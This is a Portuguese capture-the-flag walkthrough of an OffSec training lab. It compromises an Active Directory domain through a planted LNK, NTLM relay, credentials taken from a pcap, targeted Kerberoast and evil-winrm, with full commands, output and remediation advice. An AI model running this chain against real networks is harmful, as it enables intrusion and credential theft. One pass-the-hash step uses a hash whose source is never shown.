---
tags: [pentest, ctf, writeup, "OffSec", "smb, ntlm-relay, kerberoast"]
alvo: "192.168.131.172-174"
hostname: "laser.com"
plataforma: "OffSec PEN200 Challenge Labs"
servico: "SMB, WinRM, Active Directory"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-10-01"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Laser (Challenge 10)

> **📁 Artefatos:** nenhum script externo criado — ataque 100% com ferramentas nativas (nxc, impacket-ntlmrelayx, evil-winrm).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração SMB](#fase-2--enumeração-smb)
- [Fase 3 — NTLM Relay (MS01 → MS02)](#fase-3--ntlm-relay-ms01--ms02)
- [Fase 4 — Pós-exploração no MS02](#fase-4--pós-exploração-no-ms02)
- [Fase 5 — Lateral Movement para DC01 (Targeted Kerberoast)](#fase-5--lateral-movement-para-dc01-targeted-kerberoast)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → SMB sem signing em MS01/MS02
  → Apps share com WRITE → nxc slinky → LNK malicioso
    → carl.dean acessa share → NTLM auth capturada
      → ntlmrelayx relay → MS02 (carl.dean = admin local)
        → ntlmrelayx -socks → SOCKS proxy
          → proxychains smbclient C$ → pcap + proof.txt MS02
            → pcap: yulia.weber:Yulia@Laser777 (HTTP POST em texto claro)
              → yulia.weber (GenericWrite sobre boris.crawford)
                → Targeted Kerberoast → hash TGS boris.crawford
                  → hashcat -m 13100 → zxcvbnm
                    → evil-winrm DC01 (Domain Admin) → flags DC01
```

**Resumo executivo:** O ambiente Laser tem SMB signing desabilitado em MS01 e MS02, permitindo relay de NTLM. Um share SMB com permissão de escrita (Apps em MS01) foi usado para plantar um arquivo LNK malicioso via `nxc slinky`, forçando o usuário carl.dean a se autenticar contra o atacante. O hash foi relayado para o MS02 onde carl.dean é admin local — via SOCKS proxy foi possível acessar o C$ e extrair um pcap com credenciais em texto claro (yulia.weber). Por fim, o ACL path no AD (GenericWrite → Targeted Kerberoast) deu acesso ao Domain Controller como Domain Admin.

---

## Como pensar neste alvo

- **Observação inicial:** Três hosts Windows num domínio (`laser.com`). SMB aberto em todos. MS01 tem share `Apps` com permissão READ/WRITE para o usuário fornecido.
- **Restrição:** Não se tem senha de admin local; NTLM relay requer que o SMB signing esteja desabilitado no alvo do relay.
- **Pergunta ofensiva:** "SMB signing está desabilitado em algum host? Há share com escrita?" → sim para ambos.
- **Hipótese:** Plantar LNK no share → capturar autenticação NTLM de quem navega a pasta → relay para host sem signing.
- **Teste → resultado:** `nxc smb --gen-relay-list` confirmou MS01 e MS02 sem signing; `nxc slinky` criou o LNK; `ntlmrelayx` capturou e relayou o hash de carl.dean com sucesso para MS02.
- **Pivô:** Sem conseguir dump SAM por BrokenPipe, usou-se `-socks` para manter a sessão autenticada e acessar C$ diretamente com smbclient via proxychains — obteve pcap com credenciais.
- **ACL path:** BloodHound (SharpHound) revelou yulia.weber com GenericWrite sobre boris.crawford → Targeted Kerberoast → crack → WinRM no DC01 como Domain Admin.

---

## Conceitos para iniciante total

### NTLM Relay

- **O que é:** Quando um cliente Windows tenta autenticar num servidor SMB, ele envia um desafio-resposta criptográfico (NTLMv2). O atacante, ao interceptar esse fluxo, pode *repassar* a autenticação para outro host sem jamais saber a senha.
- **Por que o bug existe:** O protocolo NTLM não vincula a autenticação a uma sessão TLS ou a um servidor específico. Se SMB signing estiver desabilitado no alvo, o servidor aceita a autenticação retransmitida.
- **Efeito prático:** O atacante autentica no host alvo com os privilégios da vítima, sem conhecer a senha.
- **Analogia:** É como interceptar uma chave de acesso num cofre à prova de cópia — você não sabe o código, mas usa a chave original enquanto ela ainda está na fechadura.

### Malicious LNK (slinky)

- **O que é:** Um arquivo `.lnk` (atalho do Windows) pode apontar para um caminho UNC (`\\IP_ATACANTE\share`). Quando o Explorer renderiza a pasta contendo o LNK, o Windows tenta autenticar no caminho UNC automaticamente.
- **Por que o bug existe:** Windows tenta resolver caminhos UNC em segundo plano ao renderizar ícones — comportamento de "conveniência" que vaza a autenticação NTLM.
- **Efeito prático:** Qualquer usuário que abrir a pasta com o LNK dispara uma autenticação NTLM sem nenhuma interação.

### SOCKS Proxy via ntlmrelayx

- **O que é:** Com a flag `-socks`, o ntlmrelayx mantém a sessão SMB autenticada aberta e expõe um proxy SOCKS local. Ferramentas como `smbclient` podem ser tuneladas por esse proxy para operar *como o usuário relayado* sem conhecer sua senha.
- **Efeito prático:** Acessar C$, baixar arquivos, enumerar o host — tudo com os privilégios da vítima.

### Targeted Kerberoast

- **O que é:** Kerberoast é um ataque que solicita um ticket TGS (Ticket Granting Service) para uma conta com SPN registrado. O TGS é cifrado com o hash da senha do usuário — pode ser craqueado offline.
- **Targeted:** Quando o atacante tem `GenericWrite` sobre uma conta, pode *adicionar um SPN arbitrário* nela, tornar a conta "kerberoastável", solicitar o TGS e depois remover o SPN.
- **Por que o bug existe:** O Kerberos foi desenhado para autenticar serviços; adicionar SPNs é operação legítima de admin. O abuso explora que qualquer usuário do domínio pode solicitar TGS para qualquer SPN.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP DC01 | `192.168.131.172` |
| IP MS01 | `192.168.131.173` |
| IP MS02 | `192.168.131.174` |
| IP atacante (tun0) | `192.168.45.167` |
| Cred inicial | `Eric.Wallows / EricLikesRunning800` |
| Ferramentas usadas | `nmap, nxc (netexec), impacket-ntlmrelayx, proxychains, smbclient, evil-winrm, hashcat` |
| Wordlist | `/usr/share/wordlists/rockyou.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas (todos os hosts)

**Hipótese/Objetivo:** Identificar superfície de ataque nos três hosts.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.172-174
```

**Saída obtida:**

```
MS01 (192.168.131.173):
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
5985/tcp open  wsman

MS02 (192.168.131.174):
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
5985/tcp open  wsman

DC01 (192.168.131.172):
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
```

**O que observar:** MS01 e MS02 têm apenas SMB e WinRM — sem serviço web. DC01 com LDAP/Kerberos confirma o Domain Controller. WinRM (5985) aberto em todos permite movimento lateral se houver credenciais.

### Etapa 2 — SMB Signing check

**Hipótese/Objetivo:** NTLM relay só funciona contra hosts sem SMB signing obrigatório.

```bash
nxc smb 192.168.131.172-174 -u 'Eric.Wallows' -p 'EricLikesRunning800' --gen-relay-list smb_targets.txt
```

**Saída obtida:**

```
SMB  192.168.131.172  445  DC01  signing: True   (obrigatório — não relayável)
SMB  192.168.131.173  445  MS01  signing: False  (relay possível)
SMB  192.168.131.174  445  MS02  signing: False  (relay possível)

cat smb_targets.txt
192.168.131.173
192.168.131.174
```

**O que observar:** DC01 tem signing obrigatório — não é alvo de relay. MS01 e MS02 são vulneráveis.

---

## Fase 2 — Enumeração SMB

**Hipótese/Objetivo:** Identificar shares acessíveis e com permissão de escrita para plantar o LNK.

```bash
nxc smb 192.168.131.173 -u 'Eric.Wallows' -p 'EricLikesRunning800' --shares
```

**Saída obtida:**

```
Share       Permissions
-----       -----------
ADMIN$      
Apps        READ,WRITE
C$          
IPC$        READ
```

**O que observar:** Share `Apps` tem permissão de escrita — vetor para o ataque slinky.

```bash
smbclient //192.168.131.173/Apps/ -U 'laser.com/Eric.Wallows%EricLikesRunning800'
smb: \> dir
  Event Viewer.lnk      A  1168  Sat Sep 15 03:12:46 2018
  Print Management.lnk  A  1118  Sat Sep 15 03:13:16 2018
  Services.lnk          A  1158  Sat Sep 15 03:12:52 2018
  Task Scheduler.lnk    A  1132  Sat Sep 15 03:12:23 2018
```

**Decisão tomada:** Share de atalhos administrativos — pasta acessada periodicamente por algum usuário privilegiado. Plantar LNK malicioso aqui.

---

## Fase 3 — NTLM Relay (MS01 → MS02)

### Etapa 1 — Iniciar listener ntlmrelayx

```bash
impacket-ntlmrelayx --no-http-server -smb2support -tf smb_targets.txt -socks
```

| Flag | O que faz |
|---|---|
| `--no-http-server` | Desabilita o servidor HTTP do relay (usa só SMB) |
| `-smb2support` | Suporte ao protocolo SMBv2 |
| `-tf smb_targets.txt` | Lista de alvos para relay |
| `-socks` | Mantém sessão autenticada como proxy SOCKS |

### Etapa 2 — Plantar LNK malicioso no share

Em outro terminal:

```bash
nxc smb 192.168.131.173 -u 'Eric.Wallows' -p 'EricLikesRunning800' \
    -M slinky -o SERVER=192.168.45.167 NAME=important
```

**Saída obtida:**

```
SLINKY  192.168.131.173  445  MS01  [+] Found writable share: Apps
SLINKY  192.168.131.173  445  MS01  [+] Created LNK file on the Apps share
```

**O que acontece:** O arquivo `important.lnk` foi criado no share `Apps`. Quando `carl.dean` abre a pasta (monitorada automaticamente), o Explorer tenta resolver `\\192.168.45.167\...` e envia autenticação NTLMv2.

### Etapa 3 — Capturar e relaiar o hash

**Saída no terminal do ntlmrelayx (aguardar ~1 min):**

```
[*] (SMB) Incoming connection from LASER/carl.dean at MS01
[*] SMBD-Thread-4: Connection from LASER/CARL.DEAN@192.168.131.173
[*] Authenticating against smb://192.168.131.174 as LASER/CARL.DEAN SUCCEED
[*] SOCKS: Adding LASER/CARL.DEAN@192.168.131.174(445) to active SOCKS connection. Enjoy
```

**O que observar:** `SUCCEED` = carl.dean é admin local no MS02. A sessão fica ativa no proxy SOCKS.

### Etapa 4 — Acessar C$ via SOCKS proxy

Configurar proxychains para porta 1080 (padrão ntlmrelayx -socks):

```bash
# /etc/proxychains4.conf: socks4 127.0.0.1 1080

proxychains smbclient //192.168.131.174/C$ -U 'LASER/carl.dean' --no-pass
```

```
smb: \> cd Users\Administrator\Desktop\
smb: \Users\Administrator\Desktop\> get proof.txt
smb: \> cd ..\Documents\
smb: \Users\Administrator\Documents\> get traffic-capture-latest.pcapng
```

**proof.txt MS02:** `5952865fc5a061e26c760d86c96b7be0`

---

## Fase 4 — Pós-exploração no MS02

### Análise do pcap — extração de credenciais

O arquivo `traffic-capture-latest.pcapng` contém tráfego HTTP capturado internamente na rede.

```bash
strings /tmp/traffic-capture-latest.pcapng | grep -A5 "POST /login"
```

**Saída obtida (linhas ~7784-7791 do arquivo):**

```
POST /login HTTP/1.1
Host: 192.168.118.2:5000
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

username=yulia.weber&password=Yulia@Laser777
```

**Credenciais extraídas:** `yulia.weber : Yulia@Laser777`

### BloodHound — mapeamento de ACLs

Com as credenciais de yulia.weber, executou-se SharpHound para mapear o AD:

```bash
# No WinRM do MS02 (usando Pass-the-Hash do Administrator):
evil-winrm -i 192.168.131.174 -u 'administrator' -H '15759746f66f2da88d58f0160f8ee676'
*Evil-WinRM* PS> .\SharpHound.exe --ldapusername Eric.Wallows --ldappassword EricLikesRunning800
```

**Descoberta crítica no BloodHound:**

```
YULIA.WEBER@LASER.COM  →[GenericWrite]→  BORIS.CRAWFORD@LASER.COM
BORIS.CRAWFORD@LASER.COM  →[MemberOf]→  DOMAIN ADMINS@LASER.COM
```

**O que observar:** GenericWrite sobre boris.crawford permite adicionar SPN → Targeted Kerberoast.

---

## Fase 5 — Lateral Movement para DC01 (Targeted Kerberoast)

### Etapa 1 — Targeted Kerberoast via targetedKerberoast.py

```bash
./targetedKerberoast.py -v -d 'laser.com' -u 'yulia.weber' -p 'Yulia@Laser777' \
    --dc-ip 192.168.131.172
```

**Saída obtida:**

```
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[VERBOSE] SPN added successfully for (boris.crawford)
[+] Printing hash for (boris.crawford)
$krb5tgs$23$*boris.crawford$LASER.COM$laser.com/boris.crawford*$b04a433f61b2a33ac5fa54af...
[VERBOSE] SPN removed successfully for (boris.crawford)
```

### Etapa 2 — Crack do hash TGS

```bash
hashcat -m 13100 boris.hash /usr/share/wordlists/rockyou.txt --quiet
```

| Flag | O que faz |
|---|---|
| `-m 13100` | Modo Kerberos 5 TGS-REP etype 23 (RC4) |

**Senha encontrada:** `boris.crawford : zxcvbnm`

### Etapa 3 — Acesso ao DC01 via WinRM

```bash
evil-winrm -i 192.168.131.172 -u 'boris.crawford' -p 'zxcvbnm'
```

```
*Evil-WinRM* PS C:\Users\boris.crawford\Documents>
```

### Etapa 4 — Coletar flags

```powershell
# local.txt (yulia.weber)
*Evil-WinRM* PS> type C:\Users\yulia.weber\Desktop\local.txt
69fe542ba2da980ac3d3262f17d75551

# proof.txt (Administrator)
*Evil-WinRM* PS> type C:\Users\Administrator\Desktop\proof.txt
3b29d5327374eb66d83a772ceb67a0c1
```

**Confirmação de Domain Admin:**

```powershell
*Evil-WinRM* PS> whoami /groups
LASER\Domain Admins    Group    S-1-5-21-2287908098-...
BUILTIN\Administrators Alias    S-1-5-32-544
```

---

## Flags

| Host | Arquivo | Hash |
|------|---------|------|
| MS02 | `C:\Users\Administrator\Desktop\proof.txt` | `5952865fc5a061e26c760d86c96b7be0` |
| DC01 | `C:\Users\yulia.weber\Desktop\local.txt` | `69fe542ba2da980ac3d3262f17d75551` |
| DC01 | `C:\Users\Administrator\Desktop\proof.txt` | `3b29d5327374eb66d83a772ceb67a0c1` |

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `SAM hashes extraction failed: BrokenPipeError` | Race condition: carl.dean fecha a sessão SMB antes do secretsdump completar | Usar `-socks` em vez do dump direto; acessar C$ manualmente via proxychains |
| `Error: port 445 already in use` | impacket-smbserver estava rodando ao iniciar ntlmrelayx | Matar smbserver antes de iniciar o relay |
| `STATUS_LOGON_FAILURE` ao tentar WinRM com usuário local criado via relay | UAC Remote Restrictions bloqueia não-RID500 por padrão | Setar `LocalAccountTokenFilterPolicy=1` via relay, ou usar o método SOCKS direto |
| proof.txt baixado com caracteres separados por espaço | Arquivo UTF-16 LE | `iconv -f utf-16 -t utf-8 proof.txt` |
| targetedKerberoast.py não encontrado em Kali | Ferramenta não instalada por padrão | `git clone https://github.com/ShutdownRepo/targetedKerberoast` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| NTLM Relay via share SMB | SMB signing desabilitado em MS01/MS02 | Habilitar SMB signing obrigatório: `Set-SmbServerConfiguration -RequireSecuritySignature $true` |
| LNK malicioso captura auth | Explorer resolve caminhos UNC automaticamente ao renderizar ícones | Bloquear NTLM na rede; usar Kerberos only; Group Policy: "Network security: Restrict NTLM" |
| Credenciais em pcap | Aplicação interna transmitindo credenciais via HTTP sem TLS | Forçar HTTPS em todos os serviços internos |
| GenericWrite → Targeted Kerberoast | Permissão ACL excessiva no AD | Revisar ACLs; remover GenericWrite de contas sem necessidade; habilitar Protected Users group |
| Hash TGS crackável offline | Conta usando cifra RC4 (etype 23) com senha fraca | Forçar AES (etype 18); habilitar senha forte; usar gMSA para contas de serviço |

---

## Glossário

- **NTLM (NT LAN Manager)** — protocolo de autenticação challenge-response do Windows. Vulnerável a relay quando não há signing.
- **SMB Signing** — mecanismo de integridade no protocolo SMB que assina criptograficamente os pacotes, impedindo relay.
- **LNK** — arquivo de atalho do Windows (.lnk). Pode apontar para caminhos UNC remotos, forçando autenticação ao ser renderizado.
- **NTLMv2** — versão mais segura do NTLM, mas ainda relayável se o signing estiver desabilitado.
- **Relay** — o atacante intercepta a autenticação NTLM da vítima e a retransmite para outro host, sem conhecer a senha.
- **SOCKS Proxy** — protocolo de tunelamento que permite rotear conexões TCP através de um intermediário. Usado aqui para manter sessão relay viva.
- **proxychains** — ferramenta Linux que força programas arbitrários a usarem um proxy SOCKS/HTTP.
- **Kerberoast** — ataque que solicita TGS (ticket de serviço Kerberos) para craqueamento offline da senha da conta de serviço.
- **Targeted Kerberoast** — variante do Kerberoast que usa GenericWrite para adicionar SPN a uma conta antes de solicitar o TGS.
- **SPN (Service Principal Name)** — identificador de um serviço no Kerberos. Conta com SPN pode ter TGS solicitado por qualquer usuário do domínio.
- **GenericWrite** — permissão ACL que permite modificar atributos de um objeto AD, incluindo `servicePrincipalName`.
- **TGS (Ticket Granting Service)** — ticket Kerberos que autentica um usuário num serviço específico. Cifrado com o hash da conta dona do SPN.
- **Domain Admin** — grupo AD com controle total do domínio, equivalente a root em Linux.
- **BloodHound** — ferramenta de análise de grafos de AD que mapeia caminhos de ataque via relacionamentos entre objetos.
- **SharpHound** — coletor de dados do BloodHound, executado no host Windows para exportar dados LDAP/ACL.
- **WinRM** — Windows Remote Management; protocolo que permite shells remotas (usado pelo evil-winrm).
- **evil-winrm** — ferramenta para shell WinRM com funcionalidades ofensivas (upload/download, pass-the-hash, etc.).
- **Pass-the-Hash (PtH)** — autenticação usando o hash NTLM diretamente, sem conhecer a senha em texto claro.
- **hashcat** — ferramenta de cracking de hashes offline com suporte a GPU.

---

## Checklist final

- [x] Portas: `nmap -p-` nos três hosts
- [x] SMB signing check antes de tentar relay
- [x] Share com WRITE identificado (Apps em MS01)
- [x] LNK malicioso plantado via nxc slinky
- [x] Relay confirmado com `SUCCEED` para MS02
- [x] SOCKS proxy usado quando SAM dump falhou por BrokenPipe
- [x] pcap baixado via proxychains smbclient
- [x] Credenciais extraídas do pcap (HTTP POST em texto claro)
- [x] BloodHound com SharpHound para mapear ACL path
- [x] Targeted Kerberoast via GenericWrite
- [x] Hash TGS crackado offline com hashcat
- [x] WinRM no DC01 como Domain Admin
- [x] Flags coletadas nos três hosts

---

## Cadeia de exploração resumida

```
nmap → SMB signing OFF em MS01/MS02
  → nxc --shares → Apps com WRITE
    → nxc slinky → important.lnk (aponta para 192.168.45.167)
      → ntlmrelayx -socks -tf smb_targets.txt
        → carl.dean abre pasta → NTLMv2 capturado → relay SUCCEED em MS02
          → proxychains smbclient C$ → proof.txt MS02 + traffic-capture.pcapng
            → strings pcap → yulia.weber:Yulia@Laser777 (HTTP POST)
              → evil-winrm MS02 + SharpHound → BloodHound
                → yulia.weber [GenericWrite] → boris.crawford [Domain Admin]
                  → targetedKerberoast.py → TGS hash boris.crawford
                    → hashcat -m 13100 → zxcvbnm
                      → evil-winrm DC01 como boris.crawford (DA)
                        → local.txt (yulia.weber): 69fe542ba2da980ac3d3262f17d75551
                        → proof.txt (Administrator): 3b29d5327374eb66d83a772ceb67a0c1
```
